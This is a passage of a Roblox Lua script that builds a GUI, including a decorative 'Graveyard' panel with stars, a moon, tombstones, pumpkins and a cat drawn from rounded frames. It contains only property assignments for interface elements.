G.UIStroke_7.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_7.Transparency = 0.20000000298023224
G.UIStroke_7.Parent = G.TextButton_5

-- UIScale_5 (UIScale)
G.UIScale_5 = Instance.new("UIScale")
G.UIScale_5.Parent = G.TextButton_5

-- Frame_10 (Frame)
G.Frame_10 = Instance.new("Frame")
G.Frame_10.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_10.BackgroundTransparency = 1
G.Frame_10.BorderSizePixel = 0
G.Frame_10.Size = UDim2.new(1, 0, 1, 0)
G.Frame_10.ZIndex = 4
G.Frame_10.Parent = G.TextButton_5

-- UICorner_14 (UICorner)
G.UICorner_14 = Instance.new("UICorner")
G.UICorner_14.Parent = G.Frame_10

-- Frame_11 (Frame)
G.Frame_11 = Instance.new("Frame")
G.Frame_11.BackgroundColor3 = Color3.fromRGB(234, 226, 214)
G.Frame_11.BorderSizePixel = 0
G.Frame_11.Position = UDim2.new(0.5, -5, 0.5, -1)
G.Frame_11.Size = UDim2.new(0, 10, 0, 2)
G.Frame_11.Parent = G.TextButton_5

-- UICorner_15 (UICorner)
G.UICorner_15 = Instance.new("UICorner")
G.UICorner_15.CornerRadius = UDim.new(0, 1)
G.UICorner_15.Parent = G.Frame_11

-- Frame_12 (Frame)
G.Frame_12 = Instance.new("Frame")
G.Frame_12.BackgroundColor3 = Color3.fromRGB(234, 226, 214)
G.Frame_12.BorderSizePixel = 0
G.Frame_12.Position = UDim2.new(0.5, -1, 0.5, -5)
G.Frame_12.Size = UDim2.new(0, 2, 0, 10)
G.Frame_12.Visible = false
G.Frame_12.Parent = G.TextButton_5

-- UICorner_16 (UICorner)
G.UICorner_16 = Instance.new("UICorner")
G.UICorner_16.CornerRadius = UDim.new(0, 1)
G.UICorner_16.Parent = G.Frame_12

-- Graveyard (CanvasGroup)
G.Graveyard = Instance.new("CanvasGroup")
G.Graveyard.Name = "Graveyard"
G.Graveyard.BackgroundTransparency = 1
G.Graveyard.Position = UDim2.new(0, 0, 1, -64)
G.Graveyard.Size = UDim2.new(1, 0, 0, 64)
G.Graveyard.ZIndex = 3
G.Graveyard.Parent = G.Main

-- UICorner_17 (UICorner)
G.UICorner_17 = Instance.new("UICorner")
G.UICorner_17.CornerRadius = UDim.new(0, 14)
G.UICorner_17.Parent = G.Graveyard

-- Frame_13 (Frame)
G.Frame_13 = Instance.new("Frame")
G.Frame_13.BackgroundTransparency = 1
G.Frame_13.ClipsDescendants = true
G.Frame_13.Position = UDim2.new(0, 0, 0, 14)
G.Frame_13.Size = UDim2.new(1, 0, 0, 50)
G.Frame_13.Parent = G.Graveyard

-- Frame_14 (Frame)
G.Frame_14 = Instance.new("Frame")
G.Frame_14.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_14.BackgroundTransparency = 0.69244295358657837
G.Frame_14.BorderSizePixel = 0
G.Frame_14.Position = UDim2.new(0, 48, 0, 20)
G.Frame_14.Size = UDim2.new(0, 2, 0, 2)
G.Frame_14.Parent = G.Frame_13

-- UICorner_18 (UICorner)
G.UICorner_18 = Instance.new("UICorner")
G.UICorner_18.CornerRadius = UDim.new(0, 9999)
G.UICorner_18.Parent = G.Frame_14

-- Frame_15 (Frame)
G.Frame_15 = Instance.new("Frame")
G.Frame_15.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_15.BackgroundTransparency = 0.2276478111743927
G.Frame_15.BorderSizePixel = 0
G.Frame_15.Position = UDim2.new(0, 50, 0, 2)
G.Frame_15.Size = UDim2.new(0, 2, 0, 2)
G.Frame_15.Parent = G.Frame_13

-- UICorner_19 (UICorner)
G.UICorner_19 = Instance.new("UICorner")
G.UICorner_19.CornerRadius = UDim.new(0, 9999)
G.UICorner_19.Parent = G.Frame_15

-- Frame_16 (Frame)
G.Frame_16 = Instance.new("Frame")
G.Frame_16.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_16.BackgroundTransparency = 0.8619086742401123
G.Frame_16.BorderSizePixel = 0
G.Frame_16.Position = UDim2.new(0, 81, 0, 11)
G.Frame_16.Size = UDim2.new(0, 2, 0, 2)
G.Frame_16.Parent = G.Frame_13

-- UICorner_20 (UICorner)
G.UICorner_20 = Instance.new("UICorner")
G.UICorner_20.CornerRadius = UDim.new(0, 9999)
G.UICorner_20.Parent = G.Frame_16

-- Frame_17 (Frame)
G.Frame_17 = Instance.new("Frame")
G.Frame_17.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_17.BackgroundTransparency = 0.42172637581825256
G.Frame_17.BorderSizePixel = 0
G.Frame_17.Position = UDim2.new(0, 113, 0, 9)
G.Frame_17.Size = UDim2.new(0, 2, 0, 2)
G.Frame_17.Parent = G.Frame_13

-- UICorner_21 (UICorner)
G.UICorner_21 = Instance.new("UICorner")
G.UICorner_21.CornerRadius = UDim.new(0, 9999)
G.UICorner_21.Parent = G.Frame_17

-- Frame_18 (Frame)
G.Frame_18 = Instance.new("Frame")
G.Frame_18.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_18.BackgroundTransparency = 0.18012531101703644
G.Frame_18.BorderSizePixel = 0
G.Frame_18.Position = UDim2.new(0, 226, 0, 9)
G.Frame_18.Size = UDim2.new(0, 2, 0, 2)
G.Frame_18.Parent = G.Frame_13

-- UICorner_22 (UICorner)
G.UICorner_22 = Instance.new("UICorner")
G.UICorner_22.CornerRadius = UDim.new(0, 9999)
G.UICorner_22.Parent = G.Frame_18

-- Frame_19 (Frame)
G.Frame_19 = Instance.new("Frame")
G.Frame_19.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_19.BackgroundTransparency = 0.33616232872009277
G.Frame_19.BorderSizePixel = 0
G.Frame_19.Position = UDim2.new(0, 252, 0, 20)
G.Frame_19.Size = UDim2.new(0, 2, 0, 2)
G.Frame_19.Parent = G.Frame_13

-- UICorner_23 (UICorner)
G.UICorner_23 = Instance.new("UICorner")
G.UICorner_23.CornerRadius = UDim.new(0, 9999)
G.UICorner_23.Parent = G.Frame_19

-- Frame_20 (Frame)
G.Frame_20 = Instance.new("Frame")
G.Frame_20.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_20.BackgroundTransparency = 0.44561687111854553
G.Frame_20.BorderSizePixel = 0
G.Frame_20.Position = UDim2.new(0, 153, 0, 12)
G.Frame_20.Size = UDim2.new(0, 2, 0, 2)
G.Frame_20.Parent = G.Frame_13

-- UICorner_24 (UICorner)
G.UICorner_24 = Instance.new("UICorner")
G.UICorner_24.CornerRadius = UDim.new(0, 9999)
G.UICorner_24.Parent = G.Frame_20

-- Frame_21 (Frame)
G.Frame_21 = Instance.new("Frame")
G.Frame_21.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_21.BackgroundTransparency = 0.76523339748382568
G.Frame_21.BorderSizePixel = 0
G.Frame_21.Position = UDim2.new(0, 184, 0, 4)
G.Frame_21.Size = UDim2.new(0, 2, 0, 2)
G.Frame_21.Parent = G.Frame_13

-- UICorner_25 (UICorner)
G.UICorner_25 = Instance.new("UICorner")
G.UICorner_25.CornerRadius = UDim.new(0, 9999)
G.UICorner_25.Parent = G.Frame_21

-- Frame_22 (Frame)
G.Frame_22 = Instance.new("Frame")
G.Frame_22.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_22.BackgroundTransparency = 0.56319642066955566
G.Frame_22.BorderSizePixel = 0
G.Frame_22.Position = UDim2.new(0, 170, 0, 14)
G.Frame_22.Size = UDim2.new(0, 2, 0, 2)
G.Frame_22.Parent = G.Frame_13

-- UICorner_26 (UICorner)
G.UICorner_26 = Instance.new("UICorner")
G.UICorner_26.CornerRadius = UDim.new(0, 9999)
G.UICorner_26.Parent = G.Frame_22

-- Frame_23 (Frame)
G.Frame_23 = Instance.new("Frame")
G.Frame_23.BackgroundColor3 = Color3.fromRGB(230, 196, 140)
G.Frame_23.BackgroundTransparency = 0.89999997615814209
G.Frame_23.BorderSizePixel = 0
G.Frame_23.Position = UDim2.new(0, 202, 0, -12)
G.Frame_23.Size = UDim2.new(0, 64, 0, 64)
G.Frame_23.Parent = G.Frame_13

-- UICorner_27 (UICorner)
G.UICorner_27 = Instance.new("UICorner")
G.UICorner_27.CornerRadius = UDim.new(0, 9999)
G.UICorner_27.Parent = G.Frame_23

-- Frame_24 (Frame)
G.Frame_24 = Instance.new("Frame")
G.Frame_24.BackgroundColor3 = Color3.fromRGB(205, 196, 170)
G.Frame_24.BorderSizePixel = 0
G.Frame_24.Position = UDim2.new(0, 218, 0, 4)
G.Frame_24.Size = UDim2.new(0, 32, 0, 32)
G.Frame_24.ZIndex = 2
G.Frame_24.Parent = G.Frame_13

-- UICorner_28 (UICorner)
G.UICorner_28 = Instance.new("UICorner")
G.UICorner_28.CornerRadius = UDim.new(0, 9999)
G.UICorner_28.Parent = G.Frame_24

-- Frame_25 (Frame)
G.Frame_25 = Instance.new("Frame")
G.Frame_25.BackgroundColor3 = Color3.fromRGB(184, 174, 148)
G.Frame_25.BorderSizePixel = 0
G.Frame_25.Position = UDim2.new(0, 6, 0, 8)
G.Frame_25.Size = UDim2.new(0, 7, 0, 7)
G.Frame_25.ZIndex = 2
G.Frame_25.Parent = G.Frame_24

-- UICorner_29 (UICorner)
G.UICorner_29 = Instance.new("UICorner")
G.UICorner_29.CornerRadius = UDim.new(0, 9999)
G.UICorner_29.Parent = G.Frame_25

-- Frame_26 (Frame)
G.Frame_26 = Instance.new("Frame")
G.Frame_26.BackgroundColor3 = Color3.fromRGB(184, 174, 148)
G.Frame_26.BorderSizePixel = 0
G.Frame_26.Position = UDim2.new(0, 18, 0, 17)
G.Frame_26.Size = UDim2.new(0, 5, 0, 5)
G.Frame_26.ZIndex = 2
G.Frame_26.Parent = G.Frame_24

-- UICorner_30 (UICorner)
G.UICorner_30 = Instance.new("UICorner")
G.UICorner_30.CornerRadius = UDim.new(0, 9999)
G.UICorner_30.Parent = G.Frame_26

-- Frame_27 (Frame)
G.Frame_27 = Instance.new("Frame")
G.Frame_27.BackgroundColor3 = Color3.fromRGB(24, 14, 34)
G.Frame_27.BorderSizePixel = 0
G.Frame_27.Position = UDim2.new(0, -410, 0, 22)
G.Frame_27.Size = UDim2.new(0, 1200, 0, 1200)
G.Frame_27.ZIndex = 4
G.Frame_27.Parent = G.Frame_13

-- UICorner_31 (UICorner)
G.UICorner_31 = Instance.new("UICorner")
G.UICorner_31.CornerRadius = UDim.new(0, 9999)
G.UICorner_31.Parent = G.Frame_27

-- Frame_28 (Frame)
G.Frame_28 = Instance.new("Frame")
G.Frame_28.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_28.BorderSizePixel = 0
G.Frame_28.Position = UDim2.new(0, 168, 0, 2)
G.Frame_28.Size = UDim2.new(0, 3, 0, 8)
G.Frame_28.ZIndex = 5
G.Frame_28.Parent = G.Frame_13

-- Frame_29 (Frame)
G.Frame_29 = Instance.new("Frame")
G.Frame_29.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_29.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_29.BorderSizePixel = 0
G.Frame_29.Position = UDim2.new(0, 177, 0, 12)
G.Frame_29.Rotation = 45
G.Frame_29.Size = UDim2.new(0, 17, 0, 17)
G.Frame_29.ZIndex = 5
G.Frame_29.Parent = G.Frame_13

-- Frame_30 (Frame)
G.Frame_30 = Instance.new("Frame")
G.Frame_30.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_30.BorderSizePixel = 0
G.Frame_30.Position = UDim2.new(0, 166, 0, 12)
G.Frame_30.Size = UDim2.new(0, 22, 0, 17)
G.Frame_30.ZIndex = 6
G.Frame_30.Parent = G.Frame_13

-- Frame_31 (Frame)
G.Frame_31 = Instance.new("Frame")
G.Frame_31.BackgroundColor3 = Color3.fromRGB(220, 160, 70)
G.Frame_31.BackgroundTransparency = 0.050035309046506882
G.Frame_31.BorderSizePixel = 0
G.Frame_31.Position = UDim2.new(0, 170, 0, 16)
G.Frame_31.Size = UDim2.new(0, 4, 0, 5)
G.Frame_31.ZIndex = 7
G.Frame_31.Parent = G.Frame_13

-- Frame_32 (Frame)
G.Frame_32 = Instance.new("Frame")
G.Frame_32.BackgroundColor3 = Color3.fromRGB(220, 160, 70)
G.Frame_32.BackgroundTransparency = 0.27795130014419556
G.Frame_32.BorderSizePixel = 0
G.Frame_32.Position = UDim2.new(0, 180, 0, 16)
G.Frame_32.Size = UDim2.new(0, 4, 0, 5)
G.Frame_32.ZIndex = 7
G.Frame_32.Parent = G.Frame_13

-- Frame_33 (Frame)
G.Frame_33 = Instance.new("Frame")
G.Frame_33.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_33.BorderSizePixel = 0
G.Frame_33.Position = UDim2.new(0, -710, 0, 30)
G.Frame_33.Size = UDim2.new(0, 1600, 0, 1600)
G.Frame_33.ZIndex = 8
G.Frame_33.Parent = G.Frame_13

-- UICorner_32 (UICorner)
G.UICorner_32 = Instance.new("UICorner")
G.UICorner_32.CornerRadius = UDim.new(0, 9999)
G.UICorner_32.Parent = G.Frame_33

-- Frame_34 (Frame)
G.Frame_34 = Instance.new("Frame")
G.Frame_34.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_34.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_34.BorderSizePixel = 0
G.Frame_34.Position = UDim2.new(0, 41, 0, 20)
G.Frame_34.Rotation = -85.426078796386719
G.Frame_34.Size = UDim2.new(0, 26, 0, 3)
G.Frame_34.ZIndex = 9
G.Frame_34.Parent = G.Frame_13

-- Frame_35 (Frame)
G.Frame_35 = Instance.new("Frame")
G.Frame_35.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_35.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_35.BorderSizePixel = 0
G.Frame_35.Position = UDim2.new(0, 35, 0, 15)
G.Frame_35.Rotation = -138.99090576171875
G.Frame_35.Size = UDim2.new(0, 16, 0, 2)
G.Frame_35.ZIndex = 9
G.Frame_35.Parent = G.Frame_13

-- Frame_36 (Frame)
G.Frame_36 = Instance.new("Frame")
G.Frame_36.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_36.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_36.BorderSizePixel = 0
G.Frame_36.Position = UDim2.new(0, 47, 0, 9)
G.Frame_36.Rotation = -45
G.Frame_36.Size = UDim2.new(0, 15, 0, 2)
G.Frame_36.ZIndex = 9
G.Frame_36.Parent = G.Frame_13

-- Frame_37 (Frame)
G.Frame_37 = Instance.new("Frame")
G.Frame_37.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_37.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_37.BorderSizePixel = 0
G.Frame_37.Position = UDim2.new(0, 46, 0, 23)
G.Frame_37.Rotation = -28.61046028137207
G.Frame_37.Size = UDim2.new(0, 13, 0, 1)
G.Frame_37.ZIndex = 9
G.Frame_37.Parent = G.Frame_13

-- Frame_38 (Frame)
G.Frame_38 = Instance.new("Frame")
G.Frame_38.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_38.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_38.BorderSizePixel = 0
G.Frame_38.Position = UDim2.new(0, 29, 0, 7)
G.Frame_38.Rotation = -119.74488067626953
G.Frame_38.Size = UDim2.new(0, 8, 0, 1)
G.Frame_38.ZIndex = 9
G.Frame_38.Parent = G.Frame_13

-- Frame_39 (Frame)
G.Frame_39 = Instance.new("Frame")
G.Frame_39.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_39.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_39.BorderSizePixel = 0
G.Frame_39.Position = UDim2.new(0, 54, 0, 4)
G.Frame_39.Rotation = -18.434947967529297
G.Frame_39.Size = UDim2.new(0, 6, 0, 1)
G.Frame_39.ZIndex = 9
G.Frame_39.Parent = G.Frame_13

-- Frame_40 (Frame)
G.Frame_40 = Instance.new("Frame")
G.Frame_40.BackgroundColor3 = Color3.fromRGB(44, 36, 54)
G.Frame_40.BorderSizePixel = 0
G.Frame_40.Position = UDim2.new(0, 70, 0, 18)
G.Frame_40.Size = UDim2.new(0, 10, 0, 16)
G.Frame_40.ZIndex = 9
G.Frame_40.Parent = G.Frame_13

-- UICorner_33 (UICorner)
G.UICorner_33 = Instance.new("UICorner")
G.UICorner_33.CornerRadius = UDim.new(0, 5)
G.UICorner_33.Parent = G.Frame_40

-- Frame_41 (Frame)
G.Frame_41 = Instance.new("Frame")
G.Frame_41.BackgroundColor3 = Color3.fromRGB(44, 36, 54)
G.Frame_41.BorderSizePixel = 0
G.Frame_41.Position = UDim2.new(0, 86, 0, 22)
G.Frame_41.Size = UDim2.new(0, 8, 0, 12)
G.Frame_41.ZIndex = 9
G.Frame_41.Parent = G.Frame_13

-- UICorner_34 (UICorner)
G.UICorner_34 = Instance.new("UICorner")
G.UICorner_34.CornerRadius = UDim.new(0, 4)
G.UICorner_34.Parent = G.Frame_41

-- Frame_42 (Frame)
G.Frame_42 = Instance.new("Frame")
G.Frame_42.BackgroundColor3 = Color3.fromRGB(44, 36, 54)
G.Frame_42.BorderSizePixel = 0
G.Frame_42.Position = UDim2.new(0, 104, 0, 18)
G.Frame_42.Size = UDim2.new(0, 2, 0, 14)
G.Frame_42.ZIndex = 9
G.Frame_42.Parent = G.Frame_13

-- Frame_43 (Frame)
G.Frame_43 = Instance.new("Frame")
G.Frame_43.BackgroundColor3 = Color3.fromRGB(44, 36, 54)
G.Frame_43.BorderSizePixel = 0
G.Frame_43.Position = UDim2.new(0, 101, 0, 21)
G.Frame_43.Size = UDim2.new(0, 9, 0, 2)
G.Frame_43.ZIndex = 9
G.Frame_43.Parent = G.Frame_13

-- Frame_44 (Frame)
G.Frame_44 = Instance.new("Frame")
G.Frame_44.BackgroundTransparency = 1
G.Frame_44.Position = UDim2.new(0, 114, 0, 19)
G.Frame_44.Size = UDim2.new(0, 18, 0, 15)
G.Frame_44.ZIndex = 10
G.Frame_44.Parent = G.Frame_13

-- Frame_45 (Frame)
G.Frame_45 = Instance.new("Frame")
G.Frame_45.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_45.BackgroundColor3 = Color3.fromRGB(196, 92, 28)
G.Frame_45.BackgroundTransparency = 0.81578707695007324
G.Frame_45.BorderSizePixel = 0
G.Frame_45.Position = UDim2.new(0.5, 0, 0.55000001192092896, 0)
G.Frame_45.Size = UDim2.new(0, 34, 0, 30)
G.Frame_45.Parent = G.Frame_44

-- UICorner_35 (UICorner)
G.UICorner_35 = Instance.new("UICorner")
G.UICorner_35.CornerRadius = UDim.new(0, 9999)
G.UICorner_35.Parent = G.Frame_45

-- Frame_46 (Frame)
G.Frame_46 = Instance.new("Frame")
G.Frame_46.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_46.BackgroundColor3 = Color3.fromRGB(70, 104, 26)
G.Frame_46.BorderSizePixel = 0
G.Frame_46.Position = UDim2.new(0.5, 0, 0, 1)
G.Frame_46.Size = UDim2.new(0, 3, 0, 5)
G.Frame_46.Parent = G.Frame_44

-- Frame_47 (Frame)
G.Frame_47 = Instance.new("Frame")
G.Frame_47.BackgroundColor3 = Color3.fromRGB(196, 92, 28)
G.Frame_47.BorderSizePixel = 0
G.Frame_47.Size = UDim2.new(1, 0, 1, 0)
G.Frame_47.Parent = G.Frame_44

-- UICorner_36 (UICorner)
G.UICorner_36 = Instance.new("UICorner")
G.UICorner_36.CornerRadius = UDim.new(0, 9999)
G.UICorner_36.Parent = G.Frame_47

-- Frame_48 (Frame)
G.Frame_48 = Instance.new("Frame")
G.Frame_48.AnchorPoint = Vector2.new(0.5, 0)
G.Frame_48.BackgroundColor3 = Color3.fromRGB(166, 72, 20)
G.Frame_48.BorderSizePixel = 0
G.Frame_48.Position = UDim2.new(0.30000001192092896, 0, 0, 0)
G.Frame_48.Size = UDim2.new(0.2800000011920929, 0, 1, 0)
G.Frame_48.ZIndex = 2
G.Frame_48.Parent = G.Frame_44

-- UICorner_37 (UICorner)
G.UICorner_37 = Instance.new("UICorner")
G.UICorner_37.CornerRadius = UDim.new(0, 9999)
G.UICorner_37.Parent = G.Frame_48

-- Frame_49 (Frame)
G.Frame_49 = Instance.new("Frame")
G.Frame_49.AnchorPoint = Vector2.new(0.5, 0)
G.Frame_49.BackgroundColor3 = Color3.fromRGB(166, 72, 20)
G.Frame_49.BorderSizePixel = 0
G.Frame_49.Position = UDim2.new(0.69999998807907104, 0, 0, 0)
G.Frame_49.Size = UDim2.new(0.2800000011920929, 0, 1, 0)
G.Frame_49.ZIndex = 2
G.Frame_49.Parent = G.Frame_44

-- UICorner_38 (UICorner)
G.UICorner_38 = Instance.new("UICorner")
G.UICorner_38.CornerRadius = UDim.new(0, 9999)
G.UICorner_38.Parent = G.Frame_49

-- Frame_50 (Frame)
G.Frame_50 = Instance.new("Frame")
G.Frame_50.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_50.BackgroundColor3 = Color3.fromRGB(52, 20, 2)
G.Frame_50.BorderSizePixel = 0
G.Frame_50.Position = UDim2.new(0.31999999284744263, 0, 0.37999999523162842, 0)
G.Frame_50.Rotation = 45
G.Frame_50.Size = UDim2.new(0, 3, 0, 3)
G.Frame_50.ZIndex = 3
G.Frame_50.Parent = G.Frame_44

-- Frame_51 (Frame)
G.Frame_51 = Instance.new("Frame")
G.Frame_51.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_51.BackgroundColor3 = Color3.fromRGB(52, 20, 2)
G.Frame_51.BorderSizePixel = 0
G.Frame_51.Position = UDim2.new(0.68000000715255737, 0, 0.37999999523162842, 0)
G.Frame_51.Rotation = 45
G.Frame_51.Size = UDim2.new(0, 3, 0, 3)
G.Frame_51.ZIndex = 3
G.Frame_51.Parent = G.Frame_44

-- Frame_52 (Frame)
G.Frame_52 = Instance.new("Frame")
G.Frame_52.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_52.BackgroundColor3 = Color3.fromRGB(52, 20, 2)
G.Frame_52.BorderSizePixel = 0
G.Frame_52.Position = UDim2.new(0.5, 0, 0.69999998807907104, 0)
G.Frame_52.Size = UDim2.new(0, 9, 0, 2)
G.Frame_52.ZIndex = 3
G.Frame_52.Parent = G.Frame_44

-- UICorner_39 (UICorner)
G.UICorner_39 = Instance.new("UICorner")
G.UICorner_39.CornerRadius = UDim.new(0, 2)
G.UICorner_39.Parent = G.Frame_52

-- Frame_53 (Frame)
G.Frame_53 = Instance.new("Frame")
G.Frame_53.BackgroundTransparency = 1
G.Frame_53.Position = UDim2.new(0, 136, 0, 23)
G.Frame_53.Size = UDim2.new(0, 14, 0, 12)
G.Frame_53.ZIndex = 10
G.Frame_53.Parent = G.Frame_13

-- Frame_54 (Frame)
G.Frame_54 = Instance.new("Frame")
G.Frame_54.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_54.BackgroundColor3 = Color3.fromRGB(196, 92, 28)
G.Frame_54.BackgroundTransparency = 0.81901717185974121
G.Frame_54.BorderSizePixel = 0
G.Frame_54.Position = UDim2.new(0.5, 0, 0.55000001192092896, 0)
G.Frame_54.Size = UDim2.new(0, 27, 0, 24)
G.Frame_54.Parent = G.Frame_53

-- UICorner_40 (UICorner)
G.UICorner_40 = Instance.new("UICorner")
G.UICorner_40.CornerRadius = UDim.new(0, 9999)
G.UICorner_40.Parent = G.Frame_54

-- Frame_55 (Frame)
G.Frame_55 = Instance.new("Frame")
G.Frame_55.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_55.BackgroundColor3 = Color3.fromRGB(70, 104, 26)
G.Frame_55.BorderSizePixel = 0
G.Frame_55.Position = UDim2.new(0.5, 0, 0, 1)
G.Frame_55.Size = UDim2.new(0, 2, 0, 4)
G.Frame_55.Parent = G.Frame_53

-- Frame_56 (Frame)
G.Frame_56 = Instance.new("Frame")
G.Frame_56.BackgroundColor3 = Color3.fromRGB(196, 92, 28)
G.Frame_56.BorderSizePixel = 0
G.Frame_56.Size = UDim2.new(1, 0, 1, 0)
G.Frame_56.Parent = G.Frame_53

-- UICorner_41 (UICorner)
G.UICorner_41 = Instance.new("UICorner")
G.UICorner_41.CornerRadius = UDim.new(0, 9999)
G.UICorner_41.Parent = G.Frame_56

-- Frame_57 (Frame)
G.Frame_57 = Instance.new("Frame")
G.Frame_57.AnchorPoint = Vector2.new(0.5, 0)
G.Frame_57.BackgroundColor3 = Color3.fromRGB(166, 72, 20)
G.Frame_57.BorderSizePixel = 0
G.Frame_57.Position = UDim2.new(0.30000001192092896, 0, 0, 0)
G.Frame_57.Size = UDim2.new(0.2800000011920929, 0, 1, 0)
G.Frame_57.ZIndex = 2
G.Frame_57.Parent = G.Frame_53

-- UICorner_42 (UICorner)
G.UICorner_42 = Instance.new("UICorner")
G.UICorner_42.CornerRadius = UDim.new(0, 9999)
G.UICorner_42.Parent = G.Frame_57

-- Frame_58 (Frame)
G.Frame_58 = Instance.new("Frame")
G.Frame_58.AnchorPoint = Vector2.new(0.5, 0)
G.Frame_58.BackgroundColor3 = Color3.fromRGB(166, 72, 20)
G.Frame_58.BorderSizePixel = 0
G.Frame_58.Position = UDim2.new(0.69999998807907104, 0, 0, 0)
G.Frame_58.Size = UDim2.new(0.2800000011920929, 0, 1, 0)
G.Frame_58.ZIndex = 2
G.Frame_58.Parent = G.Frame_53

-- UICorner_43 (UICorner)
G.UICorner_43 = Instance.new("UICorner")
G.UICorner_43.CornerRadius = UDim.new(0, 9999)
G.UICorner_43.Parent = G.Frame_58

-- Frame_59 (Frame)
G.Frame_59 = Instance.new("Frame")
G.Frame_59.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_59.BackgroundColor3 = Color3.fromRGB(52, 20, 2)
G.Frame_59.BorderSizePixel = 0
G.Frame_59.Position = UDim2.new(0.31999999284744263, 0, 0.37999999523162842, 0)
G.Frame_59.Rotation = 45
G.Frame_59.Size = UDim2.new(0, 2, 0, 2)
G.Frame_59.ZIndex = 3
G.Frame_59.Parent = G.Frame_53

-- Frame_60 (Frame)
G.Frame_60 = Instance.new("Frame")
G.Frame_60.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_60.BackgroundColor3 = Color3.fromRGB(52, 20, 2)
G.Frame_60.BorderSizePixel = 0
G.Frame_60.Position = UDim2.new(0.68000000715255737, 0, 0.37999999523162842, 0)
G.Frame_60.Rotation = 45
G.Frame_60.Size = UDim2.new(0, 2, 0, 2)
G.Frame_60.ZIndex = 3
G.Frame_60.Parent = G.Frame_53

-- Frame_61 (Frame)
G.Frame_61 = Instance.new("Frame")
G.Frame_61.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_61.BackgroundColor3 = Color3.fromRGB(52, 20, 2)
G.Frame_61.BorderSizePixel = 0
G.Frame_61.Position = UDim2.new(0.5, 0, 0.69999998807907104, 0)
G.Frame_61.Size = UDim2.new(0, 7, 0, 2)
G.Frame_61.ZIndex = 3
G.Frame_61.Parent = G.Frame_53

-- UICorner_44 (UICorner)
G.UICorner_44 = Instance.new("UICorner")
G.UICorner_44.CornerRadius = UDim.new(0, 2)
G.UICorner_44.Parent = G.Frame_61

-- Frame_62 (Frame)
G.Frame_62 = Instance.new("Frame")
G.Frame_62.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_62.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_62.BackgroundTransparency = 0.62000000476837158
G.Frame_62.BorderSizePixel = 0
G.Frame_62.Position = UDim2.new(0, 288, 0, 45)
G.Frame_62.Rotation = 180
G.Frame_62.Size = UDim2.new(0, 46, 0, 1)
G.Frame_62.ZIndex = 12
G.Frame_62.Parent = G.Frame_13

-- Frame_63 (Frame)
G.Frame_63 = Instance.new("Frame")
G.Frame_63.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_63.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_63.BackgroundTransparency = 0.62000000476837158
G.Frame_63.BorderSizePixel = 0
G.Frame_63.Position = UDim2.new(0, 289, 0, 36)
G.Frame_63.Rotation = -157.5
G.Frame_63.Size = UDim2.new(0, 46, 0, 1)
G.Frame_63.ZIndex = 12
G.Frame_63.Parent = G.Frame_13

-- Frame_64 (Frame)
G.Frame_64 = Instance.new("Frame")
G.Frame_64.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_64.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_64.BackgroundTransparency = 0.62000000476837158
G.Frame_64.BorderSizePixel = 0
G.Frame_64.Position = UDim2.new(0, 294, 0, 28)
G.Frame_64.Rotation = -135
G.Frame_64.Size = UDim2.new(0, 46, 0, 1)
G.Frame_64.ZIndex = 12
G.Frame_64.Parent = G.Frame_13

-- Frame_65 (Frame)
G.Frame_65 = Instance.new("Frame")
G.Frame_65.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_65.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_65.BackgroundTransparency = 0.62000000476837158
G.Frame_65.BorderSizePixel = 0
G.Frame_65.Position = UDim2.new(0, 302, 0, 23)
G.Frame_65.Rotation = -112.5
G.Frame_65.Size = UDim2.new(0, 46, 0, 1)
G.Frame_65.ZIndex = 12
G.Frame_65.Parent = G.Frame_13

-- Frame_66 (Frame)
G.Frame_66 = Instance.new("Frame")
G.Frame_66.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_66.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_66.BackgroundTransparency = 0.62000000476837158
G.Frame_66.BorderSizePixel = 0
